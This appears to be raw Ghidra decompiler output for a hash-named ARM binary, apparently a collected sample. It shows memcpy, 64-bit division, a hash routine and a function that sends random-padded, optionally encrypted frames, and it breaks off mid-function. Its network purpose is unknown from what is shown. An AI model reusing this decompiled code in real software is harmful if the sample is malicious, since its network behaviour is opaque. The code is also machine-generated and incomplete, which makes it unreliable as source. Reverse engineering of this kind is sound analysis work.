/*
 * Decompiled by Ghidra 11.4.3
 * Program: 420a0da33d0530df_.f
 * Arch: ARM:LE:32:v8
 */

// ---------------------------------------------------------
// Function: entry @ 00036f70
// ---------------------------------------------------------

void processEntry entry(void)

{
  undefined4 *puVar1;
  uint extraout_r12;
  undefined1 in_ZR;
  
  puVar1 = (undefined4 *)FUN_00036f94();
  if ((bool)in_ZR) {
    puVar1 = (undefined4 *)((uint)puVar1 & extraout_r12);
  }
  FUN_0005b128(*(undefined4 *)(DAT_00036fd8 + 0x36fc4),*puVar1,puVar1 + 1,
               *(undefined4 *)(DAT_00036fdc + 0x36fcc),*(undefined4 *)(DAT_00036fd4 + 0x36fb8),0,0,
               0x36f90);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00036f94 @ 00036f94
// ---------------------------------------------------------

void FUN_00036f94(undefined4 *param_1)

{
  FUN_0005b128(*(undefined4 *)(DAT_00036fd8 + 0x36fc4),*param_1,param_1 + 1,
               *(undefined4 *)(DAT_00036fdc + 0x36fcc),*(undefined4 *)(DAT_00036fd4 + 0x36fb8),0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00036ff0 @ 00036ff0
// ---------------------------------------------------------

uint * FUN_00036ff0(uint *param_1,uint *param_2,uint param_3,byte param_4)

{
  uint *puVar1;
  uint *puVar2;
  byte *pbVar3;
  uint *puVar4;
  uint *puVar5;
  uint uVar6;
  uint unaff_r4;
  uint uVar7;
  uint unaff_r5;
  uint uVar8;
  uint unaff_r6;
  uint uVar9;
  uint unaff_r7;
  uint uVar10;
  uint unaff_r8;
  uint uVar11;
  uint unaff_r9;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  byte in_r12;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  bool bVar19;
  bool bVar20;
  
  puVar1 = param_1;
  puVar2 = param_2;
  if (3 < param_3) {
    uVar6 = -(int)param_2 & 3;
    if (uVar6 != 0) {
      bVar20 = SUB41(uVar6 >> 1,0);
      uVar16 = uVar6 << 0x1f;
      bVar19 = (int)uVar16 < 0;
      param_3 = param_3 - uVar6;
      if (bVar19) {
        uVar6 = (uint)(byte)*param_2;
        param_2 = (uint *)((int)param_2 + 1);
      }
      if (bVar20) {
        pbVar3 = (byte *)((int)param_2 + 1);
        unaff_r4 = (uint)(byte)*param_2;
        param_2 = (uint *)((int)param_2 + 2);
        uVar16 = (uint)*pbVar3;
      }
      if (bVar19) {
        puVar1 = (uint *)((int)param_1 + 1);
        *(byte *)param_1 = (byte)uVar6;
      }
      if (bVar20) {
        pbVar3 = (byte *)((int)puVar1 + 1);
        *(byte *)puVar1 = (byte)unaff_r4;
        puVar1 = (uint *)((int)puVar1 + 2);
        *pbVar3 = (byte)uVar16;
      }
    }
    param_4 = (byte)uVar6;
    in_r12 = (byte)((uint)puVar1 ^ (uint)param_2);
    if ((((uint)puVar1 ^ (uint)param_2) & 3) == 0) {
      uVar6 = -(int)puVar1 & 0x1c;
      if (uVar6 != 0) {
        if (param_3 < uVar6) {
          uVar6 = param_3 & 0x1c;
        }
        bVar20 = SUB41(uVar6 >> 4,0);
        bVar19 = (int)(uVar6 << 0x1c) < 0;
        if (bVar20) {
          unaff_r4 = *param_2;
          unaff_r5 = param_2[1];
          unaff_r6 = param_2[2];
          unaff_r7 = param_2[3];
          param_2 = param_2 + 4;
        }
        if (bVar19) {
          unaff_r8 = *param_2;
          unaff_r9 = param_2[1];
          param_2 = param_2 + 2;
        }
        puVar2 = puVar1;
        if (bVar20) {
          *puVar1 = unaff_r4;
          puVar1[1] = unaff_r5;
          puVar1[2] = unaff_r6;
          puVar1[3] = unaff_r7;
          puVar2 = puVar1 + 4;
        }
        if (bVar19) {
          *puVar2 = unaff_r8;
          puVar2[1] = unaff_r9;
          puVar2 = puVar2 + 2;
        }
        puVar1 = puVar2;
        if ((uVar6 & 4) != 0) {
          puVar1 = puVar2 + 1;
          *puVar2 = *param_2;
          param_2 = param_2 + 1;
        }
        param_3 = param_3 - uVar6;
      }
      uVar14 = param_3 - 0x20;
      uVar16 = param_3 - 0x20;
      while (uVar18 = uVar14, 0x1f < param_3) {
        unaff_r4 = *param_2;
        unaff_r5 = param_2[1];
        unaff_r6 = param_2[2];
        unaff_r7 = param_2[3];
        unaff_r8 = param_2[4];
        unaff_r9 = param_2[5];
        uVar16 = param_2[6];
        uVar14 = param_2[7];
        param_2 = param_2 + 8;
        *puVar1 = unaff_r4;
        puVar1[1] = unaff_r5;
        puVar1[2] = unaff_r6;
        puVar1[3] = unaff_r7;
        puVar1[4] = unaff_r8;
        puVar1[5] = unaff_r9;
        puVar1[6] = uVar16;
        puVar1[7] = uVar14;
        puVar1 = puVar1 + 8;
        uVar14 = uVar18 - 0x20;
        uVar16 = uVar18;
        param_3 = uVar18;
      }
      if ((uVar16 & 0x1f) != 0) {
        bVar19 = (bool)((byte)(uVar16 >> 4) & 1);
        bVar20 = (int)(uVar16 << 0x1c) < 0;
        if (bVar19) {
          unaff_r4 = *param_2;
          unaff_r5 = param_2[1];
          unaff_r6 = param_2[2];
          unaff_r7 = param_2[3];
          param_2 = param_2 + 4;
        }
        if (bVar20) {
          unaff_r8 = *param_2;
          unaff_r9 = param_2[1];
          param_2 = param_2 + 2;
        }
        if (bVar19) {
          *puVar1 = unaff_r4;
          puVar1[1] = unaff_r5;
          puVar1[2] = unaff_r6;
          puVar1[3] = unaff_r7;
          puVar1 = puVar1 + 4;
        }
        if (bVar20) {
          *puVar1 = unaff_r8;
          puVar1[1] = unaff_r9;
          puVar1 = puVar1 + 2;
        }
        bVar19 = (bool)((byte)(uVar16 >> 2) & 1);
        bVar20 = (int)(uVar16 << 0x1e) < 0;
        puVar2 = param_2;
        if (bVar19) {
          puVar2 = param_2 + 1;
          uVar6 = *param_2;
        }
        puVar4 = puVar2;
        if (bVar20) {
          puVar4 = (uint *)((int)puVar2 + 2);
          unaff_r4 = (uint)(ushort)*puVar2;
        }
        puVar2 = puVar1;
        if (bVar19) {
          puVar2 = puVar1 + 1;
          *puVar1 = uVar6;
        }
        puVar1 = puVar2;
        if (bVar20) {
          puVar1 = (uint *)((int)puVar2 + 2);
          *(short *)puVar2 = (short)unaff_r4;
        }
        if ((uVar16 & 1) != 0) {
          *(byte *)puVar1 = (byte)*puVar4;
        }
      }
      return param_1;
    }
    puVar2 = param_2;
    if (3 < param_3) {
      uVar14 = -(int)puVar1 & 3;
      uVar6 = uVar14 * 8;
      uVar18 = uVar14 * -8 + 0x20;
      puVar2 = param_2 + 1;
      uVar16 = *param_2;
      param_3 = param_3 - 4;
      puVar4 = puVar1;
      if ((int)(uVar14 << 0x1f) < 0) {
        puVar4 = (uint *)((int)puVar1 + 1);
        *(byte *)puVar1 = (byte)uVar16;
        uVar16 = uVar16 >> 8;
      }
      if (SUB41(uVar14 >> 1,0)) {
        pbVar3 = (byte *)((int)puVar4 + 1);
        *(byte *)puVar4 = (byte)uVar16;
        puVar4 = (uint *)((int)puVar4 + 2);
        *pbVar3 = (byte)(uVar16 >> 8);
        uVar16 = uVar16 >> 0x10;
      }
      puVar1 = puVar4;
      puVar5 = puVar2;
      if (3 < param_3) {
        do {
          puVar4 = puVar1;
          puVar2 = puVar5;
          if (((uint)puVar1 & 0x1c) == 0) goto LAB_0003714c;
          puVar2 = puVar5 + 1;
          param_3 = param_3 - 4;
          uVar7 = *puVar5 << (uVar18 & 0xff) | uVar16;
          uVar16 = *puVar5 >> uVar6;
          puVar4 = puVar1 + 1;
          *puVar1 = uVar7;
          puVar1 = puVar4;
          puVar5 = puVar2;
        } while (3 < param_3);
        if (3 < param_3) {
LAB_0003714c:
          uVar7 = param_3 - 0x20;
          if (0x1f < param_3) {
            if (uVar14 == 3) {
              puVar1 = puVar2 + 1;
              uVar6 = *puVar2;
              do {
                uVar8 = *puVar1;
                uVar9 = puVar1[1];
                uVar10 = puVar1[2];
                uVar11 = puVar1[3];
                uVar12 = puVar1[4];
                uVar13 = puVar1[5];
                uVar15 = puVar1[6];
                bVar20 = 0x1f < uVar7;
                uVar7 = uVar7 - 0x20;
                puVar2 = puVar1 + 7;
                uVar17 = uVar6;
                if (bVar20) {
                  puVar2 = puVar1 + 8;
                  uVar17 = puVar1[7];
                }
                *puVar4 = uVar16 | uVar6 << 8;
                puVar4[1] = uVar6 >> 0x18 | uVar8 << 8;
                puVar4[2] = uVar8 >> 0x18 | uVar9 << 8;
                puVar4[3] = uVar9 >> 0x18 | uVar10 << 8;
                puVar4[4] = uVar10 >> 0x18 | uVar11 << 8;
                puVar4[5] = uVar11 >> 0x18 | uVar12 << 8;
                puVar4[6] = uVar12 >> 0x18 | uVar13 << 8;
                puVar4[7] = uVar13 >> 0x18 | uVar15 << 8;
                puVar4 = puVar4 + 8;
                uVar16 = uVar15 >> 0x18;
                puVar1 = puVar2;
                uVar6 = uVar17;
              } while (bVar20);
            }
            else if (uVar14 == 1) {
              puVar1 = puVar2 + 1;
              uVar6 = *puVar2;
              do {
                uVar8 = *puVar1;
                uVar9 = puVar1[1];
                uVar10 = puVar1[2];
                uVar11 = puVar1[3];
                uVar12 = puVar1[4];
                uVar13 = puVar1[5];
                uVar15 = puVar1[6];
                bVar20 = 0x1f < uVar7;
                uVar7 = uVar7 - 0x20;
                puVar2 = puVar1 + 7;
                uVar17 = uVar6;
                if (bVar20) {
                  puVar2 = puVar1 + 8;
                  uVar17 = puVar1[7];
                }
                *puVar4 = uVar16 | uVar6 << 0x18;
                puVar4[1] = uVar6 >> 8 | uVar8 << 0x18;
                puVar4[2] = uVar8 >> 8 | uVar9 << 0x18;
                puVar4[3] = uVar9 >> 8 | uVar10 << 0x18;
                puVar4[4] = uVar10 >> 8 | uVar11 << 0x18;
                puVar4[5] = uVar11 >> 8 | uVar12 << 0x18;
                puVar4[6] = uVar12 >> 8 | uVar13 << 0x18;
                puVar4[7] = uVar13 >> 8 | uVar15 << 0x18;
                puVar4 = puVar4 + 8;
                uVar16 = uVar15 >> 8;
                puVar1 = puVar2;
                uVar6 = uVar17;
              } while (bVar20);
            }
            else {
              puVar1 = puVar2 + 1;
              uVar6 = *puVar2;
              do {
                uVar8 = *puVar1;
                uVar9 = puVar1[1];
                uVar10 = puVar1[2];
                uVar11 = puVar1[3];
                uVar12 = puVar1[4];
                uVar13 = puVar1[5];
                uVar15 = puVar1[6];
                bVar20 = 0x1f < uVar7;
                uVar7 = uVar7 - 0x20;
                puVar2 = puVar1 + 7;
                uVar17 = uVar6;
                if (bVar20) {
                  puVar2 = puVar1 + 8;
                  uVar17 = puVar1[7];
                }
                *puVar4 = uVar16 | uVar6 << 0x10;
                puVar4[1] = uVar6 >> 0x10 | uVar8 << 0x10;
                puVar4[2] = uVar8 >> 0x10 | uVar9 << 0x10;
                puVar4[3] = uVar9 >> 0x10 | uVar10 << 0x10;
                puVar4[4] = uVar10 >> 0x10 | uVar11 << 0x10;
                puVar4[5] = uVar11 >> 0x10 | uVar12 << 0x10;
                puVar4[6] = uVar12 >> 0x10 | uVar13 << 0x10;
                puVar4[7] = uVar13 >> 0x10 | uVar15 << 0x10;
                puVar4 = puVar4 + 8;
                uVar16 = uVar15 >> 0x10;
                puVar1 = puVar2;
                uVar6 = uVar17;
              } while (bVar20);
            }
          }
          uVar6 = 0x20 - uVar18;
          for (param_3 = uVar7 + 0x20; 3 < param_3; param_3 = param_3 - 4) {
            uVar7 = *puVar2 << (uVar18 & 0xff) | uVar16;
            uVar16 = *puVar2 >> (uVar6 & 0xff);
            *puVar4 = uVar7;
            puVar4 = puVar4 + 1;
            puVar2 = puVar2 + 1;
          }
        }
      }
      in_r12 = (byte)uVar6;
      bVar20 = (bool)((byte)(uVar18 >> 4) & 1);
      puVar1 = puVar4;
      if ((int)(uVar14 * -0x80000000) < 0) {
        puVar1 = (uint *)((int)puVar4 + 1);
        *(byte *)puVar4 = (byte)uVar16;
        uVar16 = uVar16 >> 8;
      }
      puVar4 = puVar1;
      if (bVar20) {
        puVar4 = (uint *)((int)puVar1 + 1);
        *(byte *)puVar1 = (byte)uVar16;
        uVar16 = uVar16 >> 8;
      }
      param_4 = (byte)uVar16;
      puVar1 = puVar4;
      if (bVar20) {
        puVar1 = (uint *)((int)puVar4 + 1);
        *(byte *)puVar4 = param_4;
      }
    }
  }
  bVar19 = (bool)((byte)(param_3 >> 1) & 1);
  param_3 = param_3 << 0x1f;
  bVar20 = (int)param_3 < 0;
  puVar4 = puVar2;
  if (bVar20) {
    puVar4 = (uint *)((int)puVar2 + 1);
    param_3 = (uint)(byte)*puVar2;
  }
  if (bVar19) {
    param_4 = (byte)*puVar4;
    in_r12 = *(byte *)((int)puVar4 + 1);
  }
  puVar2 = puVar1;
  if (bVar20) {
    puVar2 = (uint *)((int)puVar1 + 1);
    *(byte *)puVar1 = (byte)param_3;
  }
  if (bVar19) {
    *(byte *)puVar2 = param_4;
    *(byte *)((int)puVar2 + 1) = in_r12;
  }
  return param_1;
}


// ---------------------------------------------------------
// Function: FUN_000372f4 @ 000372f4
// ---------------------------------------------------------

ulonglong FUN_000372f4(uint param_1,uint param_2,uint param_3,uint param_4,uint *param_5)

{
  byte bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  bool bVar11;
  
  if (param_2 <= param_4 && (uint)(param_3 <= param_1) <= param_2 - param_4) {
    if (param_5 != (uint *)0x0) {
      *param_5 = param_1;
      param_5[1] = param_2;
    }
    return 0;
  }
  if (param_4 != 0) {
    uVar8 = LZCOUNT(param_4) - LZCOUNT(param_2) & 0x3f;
    uVar2 = param_3 >> (0x20 - uVar8 & 0xff) | param_4 << uVar8;
    uVar3 = uVar8 - 0x20;
    if (-1 < (int)uVar3) {
      uVar2 = param_3 << (uVar3 & 0xff);
    }
    param_3 = param_3 << uVar8;
    uVar8 = (LZCOUNT(param_4) - LZCOUNT(param_2)) + 1U & 0x3f;
    if (-1 < (int)uVar3) {
      param_3 = 0;
    }
    uVar3 = 0;
    do {
      uVar9 = uVar2 + ~param_2 + (uint)CARRY4(param_3,~param_1);
      bVar11 = param_1 < param_3;
      if ((int)uVar9 < 0) {
        param_1 = param_1 - param_3;
      }
      uVar3 = uVar3 << 1 | uVar9 >> 0x1f;
      if ((int)uVar9 < 0) {
        param_2 = param_2 - (uVar2 + bVar11);
      }
      bVar1 = (byte)uVar2;
      uVar2 = uVar2 >> 1;
      param_3 = (uint)(bVar1 & 1) << 0x1f | param_3 >> 1;
      uVar8 = uVar8 - 1;
    } while (uVar8 != 0);
    if (param_5 == (uint *)0x0) {
      return (ulonglong)uVar3;
    }
    *param_5 = param_1;
    param_5[1] = param_2;
    return (ulonglong)uVar3;
  }
  if (param_2 < param_3) {
    iVar10 = LZCOUNT(param_3);
    if (iVar10 != 0) {
      param_3 = param_3 << iVar10;
      param_2 = param_1 >> (-iVar10 & 0x1fU) | param_2 << iVar10;
      param_1 = param_1 << iVar10;
    }
    uVar2 = param_3 >> 0x10;
    uVar8 = param_2 / uVar2;
    uVar3 = param_2 - uVar8 * uVar2;
    do {
      if ((uVar8 >> 0x10 == 0) &&
         (uVar9 = uVar8 * (param_3 & 0xffff), uVar6 = param_1 >> 0x10 | uVar3 << 0x10,
         uVar9 < uVar6 || uVar9 - uVar6 == 0)) break;
      uVar3 = uVar3 + uVar2;
      uVar8 = uVar8 - 1;
    } while (uVar3 >> 0x10 == 0);
    uVar6 = (param_1 >> 0x10 | param_2 << 0x10) - uVar8 * param_3;
    uVar9 = uVar6 / uVar2;
    uVar3 = uVar6 - uVar9 * uVar2;
    do {
      if ((uVar9 >> 0x10 == 0) &&
         (uVar4 = uVar9 * (param_3 & 0xffff), uVar7 = param_1 & 0xffff | uVar3 << 0x10,
         uVar4 < uVar7 || uVar4 - uVar7 == 0)) break;
      uVar3 = uVar3 + uVar2;
      uVar9 = uVar9 - 1;
    } while (uVar3 < 0x10000);
    uVar3 = (param_1 & 0xffff | uVar6 * 0x10000) - uVar9 * param_3 >> iVar10;
    uVar2 = 0;
  }
  else {
    uVar2 = param_2 / param_3;
    iVar10 = LZCOUNT(param_3);
    param_2 = param_2 - uVar2 * param_3;
    if (iVar10 != 0) {
      param_3 = param_3 << iVar10;
      param_2 = param_2 << iVar10 | param_1 >> (-iVar10 & 0x1fU);
      param_1 = param_1 << iVar10;
    }
    uVar3 = param_3 >> 0x10;
    uVar8 = param_2 / uVar3;
    uVar9 = param_2 - uVar8 * uVar3;
    do {
      if ((uVar8 >> 0x10 == 0) &&
         (uVar6 = uVar8 * (param_3 & 0xffff), uVar4 = param_1 >> 0x10 | uVar9 << 0x10,
         uVar6 < uVar4 || uVar6 - uVar4 == 0)) break;
      uVar9 = uVar9 + uVar3;
      uVar8 = uVar8 - 1;
    } while (uVar9 >> 0x10 == 0);
    uVar4 = (param_1 >> 0x10 | param_2 << 0x10) - uVar8 * param_3;
    uVar9 = uVar4 / uVar3;
    uVar6 = uVar4 - uVar9 * uVar3;
    do {
      if ((uVar9 >> 0x10 == 0) &&
         (uVar7 = uVar9 * (param_3 & 0xffff), uVar5 = param_1 & 0xffff | uVar6 << 0x10,
         uVar7 < uVar5 || uVar7 - uVar5 == 0)) break;
      uVar6 = uVar6 + uVar3;
      uVar9 = uVar9 - 1;
    } while (uVar6 < 0x10000);
    uVar3 = (param_1 & 0xffff | uVar4 * 0x10000) - uVar9 * param_3 >> iVar10;
  }
  if (param_5 != (uint *)0x0) {
    *param_5 = uVar3;
    param_5[1] = 0;
  }
  return CONCAT44(uVar2,uVar9 + uVar8 * 0x10000);
}


// ---------------------------------------------------------
// Function: FUN_00037550 @ 00037550
// ---------------------------------------------------------

void FUN_00037550(void)

{
  FUN_000372f4();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00037574 @ 00037574
// ---------------------------------------------------------

void FUN_00037574(undefined4 *param_1,undefined1 param_2,undefined4 *param_3)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  undefined4 uVar4;
  uint uVar5;
  int extraout_r2;
  uint uVar6;
  int extraout_r2_00;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  bool bVar17;
  uint local_b4;
  int local_b0 [2];
  undefined8 uStack_a8;
  undefined8 local_a0;
  undefined8 uStack_98;
  undefined8 local_90;
  undefined8 uStack_88;
  undefined8 local_80;
  undefined8 uStack_78;
  undefined8 local_70;
  undefined8 uStack_68;
  undefined8 local_60;
  undefined8 uStack_58;
  undefined8 local_50;
  undefined8 uStack_48;
  undefined8 local_40;
  undefined8 uStack_38;
  undefined4 local_30;
  int local_2c;
  
  uVar8 = DAT_000872c4 ^ DAT_000872d4;
  uVar9 = DAT_000872c0 ^ DAT_000872d0;
  uVar11 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
  local_b4 = uVar9 << 0xd | uVar8 >> 0x13;
  uVar13 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
  uVar15 = uVar8 << 0xd | uVar9 >> 0x13;
  uVar8 = uVar8 ^ DAT_000872bc;
  uVar9 = uVar9 ^ DAT_000872b8;
  uVar10 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0 << 0x11;
  uVar14 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0;
  local_b0[0] = 0;
  local_b0[1] = 0;
  uStack_a8 = 0;
  local_a0 = 0;
  uStack_98 = 0;
  local_90 = 0;
  uStack_88 = 0;
  local_80 = 0;
  uStack_78 = 0;
  local_70 = 0;
  uStack_68 = 0;
  local_60 = 0;
  uStack_58 = 0;
  local_50 = 0;
  uStack_48 = 0;
  local_40 = 0;
  uStack_38 = 0;
  bVar17 = CARRY4(DAT_000872d0,DAT_000872b8);
  iVar2 = DAT_000872d0 + DAT_000872b8;
  iVar7 = DAT_000872d4 + DAT_000872bc;
  DAT_000872b8 = uVar9;
  DAT_000872bc = uVar8;
  DAT_000872c0 = uVar14;
  DAT_000872c4 = uVar13;
  DAT_000872c8 = uVar10;
  DAT_000872cc = uVar11;
  DAT_000872d0 = uVar15;
  DAT_000872d4 = local_b4;
  FUN_00037550(iVar2,iVar7 + (uint)bVar17,0x41,0);
  uVar16 = extraout_r2 + 0x40;
  uVar3 = 0;
  do {
    uVar12 = uVar3;
    *(uint *)((int)local_b0 + uVar12) = uVar15 + uVar9;
    *(uint *)((int)local_b0 + uVar12 + 4) = local_b4 + uVar8 + (uint)CARRY4(uVar15,uVar9);
    uVar5 = uVar11 ^ uVar8;
    uVar11 = uVar5 ^ (uVar13 << 0x11 | uVar14 >> 0xf);
    uVar3 = uVar14 ^ uVar15;
    uVar6 = uVar13 ^ local_b4;
    uVar13 = uVar5 ^ uVar13;
    local_b4 = uVar3 << 0xd | uVar6 >> 0x13;
    uVar15 = uVar6 << 0xd | uVar3 >> 0x13;
    uVar5 = uVar10 ^ uVar9;
    uVar9 = uVar3 ^ uVar9;
    uVar10 = uVar5 ^ uVar14 << 0x11;
    uVar14 = uVar5 ^ uVar14;
    uVar8 = uVar6 ^ uVar8;
    uVar3 = uVar12 + 8;
  } while (uVar12 + 0x10 <= uVar16);
  DAT_000872b8 = uVar9;
  DAT_000872bc = uVar8;
  DAT_000872c0 = uVar14;
  DAT_000872c4 = uVar13;
  DAT_000872c8 = uVar10;
  DAT_000872cc = uVar11;
  DAT_000872d0 = uVar15;
  DAT_000872d4 = local_b4;
  if (uVar3 < uVar16) {
    DAT_000872c0 = uVar10 ^ uVar9 ^ uVar14;
    DAT_000872c8 = uVar10 ^ uVar9 ^ uVar14 << 0x11;
    uVar5 = uVar14 ^ uVar15;
    DAT_000872cc = uVar11 ^ uVar8 ^ (uVar13 << 0x11 | uVar14 >> 0xf);
    uVar10 = uVar13 ^ local_b4;
    DAT_000872c4 = uVar11 ^ uVar8 ^ uVar13;
    DAT_000872bc = uVar10 ^ uVar8;
    DAT_000872b8 = uVar5 ^ uVar9;
    local_30 = uVar15 + uVar9;
    DAT_000872d4 = uVar5 << 0xd | uVar10 >> 0x13;
    local_2c = local_b4 + uVar8 + (uint)CARRY4(uVar15,uVar9);
    DAT_000872d0 = uVar10 << 0xd | uVar5 >> 0x13;
    FUN_00036ff0((int)&uStack_a8 + uVar12,&local_30,uVar16 - uVar3);
  }
  local_30 = CONCAT31(CONCAT21(local_30._2_2_,(char)uVar16),param_2);
  if (param_3 == (undefined4 *)0x0) {
    uVar1 = FUN_0005db10(0);
    uVar4 = 0;
  }
  else {
    uVar3 = param_3[2];
    uVar1 = FUN_0005db10(uVar3 & 0xffff);
    uVar4 = FUN_000378cc(*param_3,uVar3);
  }
  local_30 = CONCAT22(uVar1,(undefined2)local_30);
  local_2c = FUN_0005db08(uVar4);
  if (1 < (uint)param_1[0x1d]) {
    FUN_00037b70(param_1 + 5,param_1 + 0xd,&local_30,&local_30,8);
  }
  FUN_0005dc50(*param_1,&local_30,8);
  FUN_0005dc50(*param_1,local_b0,uVar16);
  iVar7 = extraout_r2_00;
  if (param_3 != (undefined4 *)0x0) {
    iVar7 = param_3[2];
  }
  if (param_3 != (undefined4 *)0x0 && iVar7 != 0) {
    if (1 < (uint)param_1[0x1d]) {
      FUN_00037b70(param_1 + 5,param_1 + 0xd,*param_3,*param_3,iVar7);
    }
    FUN_0005dc50(*param_1,*param_3);
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000378cc @ 000378cc
// ---------------------------------------------------------

int FUN_000378cc(int param_1,uint param_2)

{
  uint *puVar1;
  longlong lVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  
  uVar7 = param_2 >> 2;
  uVar8 = 0;
  uVar9 = 0x5fb1232a;
  uVar5 = param_2 & 3;
  if (uVar7 != 0) {
    iVar6 = param_1 + 1;
    do {
      puVar1 = (uint *)(iVar6 + -1);
      iVar6 = iVar6 + 4;
      uVar9 = *puVar1 ^ uVar9;
      uVar3 = uVar9 >> 0x1b | uVar9 << 5 | uVar8 << 5;
      uVar4 = uVar3 + uVar9;
      uVar9 = ((uVar9 | uVar8) >> 0x1b | uVar8 << 5) + uVar8 + (uint)CARRY4(uVar3,uVar9);
      uVar7 = uVar7 - 1;
      lVar2 = (ulonglong)((uVar4 >> 0xb | uVar9 * 0x200000) ^ uVar4) * 0x9e3779b1;
      uVar8 = (uint)lVar2;
      uVar9 = (uVar9 ^ uVar9 >> 0xb) * -0x61c8864f + (int)((ulonglong)lVar2 >> 0x20);
      uVar3 = uVar9 ^ uVar9 >> 0x11;
      uVar8 = (uVar8 >> 0x11 | uVar9 * 0x8000) ^ uVar8;
      uVar4 = (uint)((ulonglong)uVar8 * 0x85ebca87);
      lVar2 = (ulonglong)(uVar4 ^ (uint)((ulonglong)uVar8 * 0x80000000)) * 0x1a85ec53;
      uVar9 = (uint)lVar2;
      uVar3 = (uVar3 * -0x7a143579 +
               uVar8 * -0x61c8864f + (int)((ulonglong)uVar8 * 0x85ebca87 >> 0x20) ^
              uVar3 * -0x80000000 +
              uVar8 * -0x3d0a1abd + (int)((ulonglong)uVar8 * 0x80000000 >> 0x20)) * 0x1a85ec53 +
              uVar4 * -0x3b314602 + (int)((ulonglong)lVar2 >> 0x20);
      uVar8 = uVar3 ^ uVar3 >> 0x1d;
      uVar9 = (uVar9 >> 0x1d | uVar3 * 8) ^ uVar9;
    } while (uVar7 != 0);
  }
  if (uVar5 == 1) {
    uVar7 = 0;
  }
  else {
    if (uVar5 == 3) {
      uVar7 = (uint)*(byte *)(param_1 + (param_2 & 0xfffffffc) + 2) << 0x10;
    }
    else {
      if (uVar5 != 2) goto LAB_00037ac0;
      uVar7 = 0;
    }
    uVar7 = uVar7 | (uint)*(byte *)(param_1 + (param_2 & 0xfffffffc) + 1) << 8;
  }
  uVar7 = (uVar7 | *(byte *)(param_1 + (param_2 & 0xfffffffc))) ^ uVar9;
  uVar9 = uVar9 >> 0x1d | uVar7 << 3 | uVar8 << 3;
  uVar5 = uVar9 + uVar7;
  uVar7 = ((uVar7 | uVar8) >> 0x1d | uVar8 << 3) + uVar8 + (uint)CARRY4(uVar9,uVar7);
  uVar9 = uVar7 ^ uVar7 >> 0xd;
  uVar5 = (uVar5 >> 0xd | uVar7 * 0x80000) ^ uVar5;
  uVar7 = uVar9 ^ uVar9 >> 0x11;
  uVar5 = (uVar5 >> 0x11 | uVar9 << 0xf) ^ uVar5;
  uVar8 = (uint)((ulonglong)uVar5 * 0x85ebca87);
  lVar2 = (ulonglong)(uVar8 ^ (uint)((ulonglong)uVar5 * 0x80000000)) * 0x1a85ec53;
  uVar9 = (uint)lVar2;
  uVar7 = (uVar7 * -0x7a143579 + uVar5 * -0x61c8864f + (int)((ulonglong)uVar5 * 0x85ebca87 >> 0x20)
          ^ uVar7 * -0x80000000 + uVar5 * -0x3d0a1abd + (int)((ulonglong)uVar5 * 0x80000000 >> 0x20)
          ) * 0x1a85ec53 + uVar8 * -0x3b314602 + (int)((ulonglong)lVar2 >> 0x20);
  uVar8 = uVar7 ^ uVar7 >> 0x1d;
  uVar9 = (uVar9 >> 0x1d | uVar7 * 8) ^ uVar9;
LAB_00037ac0:
  lVar2 = (ulonglong)(((uVar9 ^ param_2) >> 0xf | uVar8 << 0x11) ^ uVar9 ^ param_2) * 0x85ebca6b;
  uVar7 = (uint)lVar2;
  uVar5 = (uVar8 ^ uVar8 >> 0xf) * -0x7a143595 + (int)((ulonglong)lVar2 >> 0x20);
  lVar2 = (ulonglong)((uVar7 >> 0xd | uVar5 * 0x80000) ^ uVar7) * 0xc2b2ae35;
  uVar7 = (uint)lVar2;
  uVar5 = (uVar5 ^ uVar5 >> 0xd) * -0x3d4d51cb + (int)((ulonglong)lVar2 >> 0x20);
  uVar9 = uVar5 ^ uVar5 >> 0x10;
  uVar7 = (uVar7 >> 0x10 | uVar5 * 0x10000) ^ uVar7;
  uVar5 = uVar9 ^ uVar5 >> 0x11;
  uVar7 = (uVar7 >> 0x11 | uVar9 << 0xf) ^ uVar7;
  uVar9 = (uint)((ulonglong)uVar7 * 0x85ebca87);
  lVar2 = (ulonglong)(uVar9 ^ (uint)((ulonglong)uVar7 * 0x80000000)) * 0x1a85ec53;
  uVar8 = (uint)lVar2;
  uVar7 = (uVar5 * -0x7a143579 + uVar7 * -0x61c8864f + (int)((ulonglong)uVar7 * 0x85ebca87 >> 0x20)
          ^ uVar5 * -0x80000000 + uVar7 * -0x3d0a1abd + (int)((ulonglong)uVar7 * 0x80000000 >> 0x20)
          ) * 0x1a85ec53 + uVar9 * -0x3b314602 + (int)((ulonglong)lVar2 >> 0x20);
  return ((uVar8 >> 0x1d | uVar7 * 8) ^ uVar8) - (uVar7 ^ uVar7 >> 0x1d);
}


// ---------------------------------------------------------
// Function: FUN_00037b70 @ 00037b70
// ---------------------------------------------------------

void FUN_00037b70(uint *param_1,uint *param_2,uint *param_3,uint *param_4,uint param_5)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  uint *puVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  int iVar23;
  uint uVar24;
  uint uVar25;
  int iVar26;
  int iVar27;
  uint uVar28;
  int iVar29;
  int iVar30;
  uint *puVar31;
  int iVar32;
  uint uVar33;
  int iVar34;
  uint *puVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
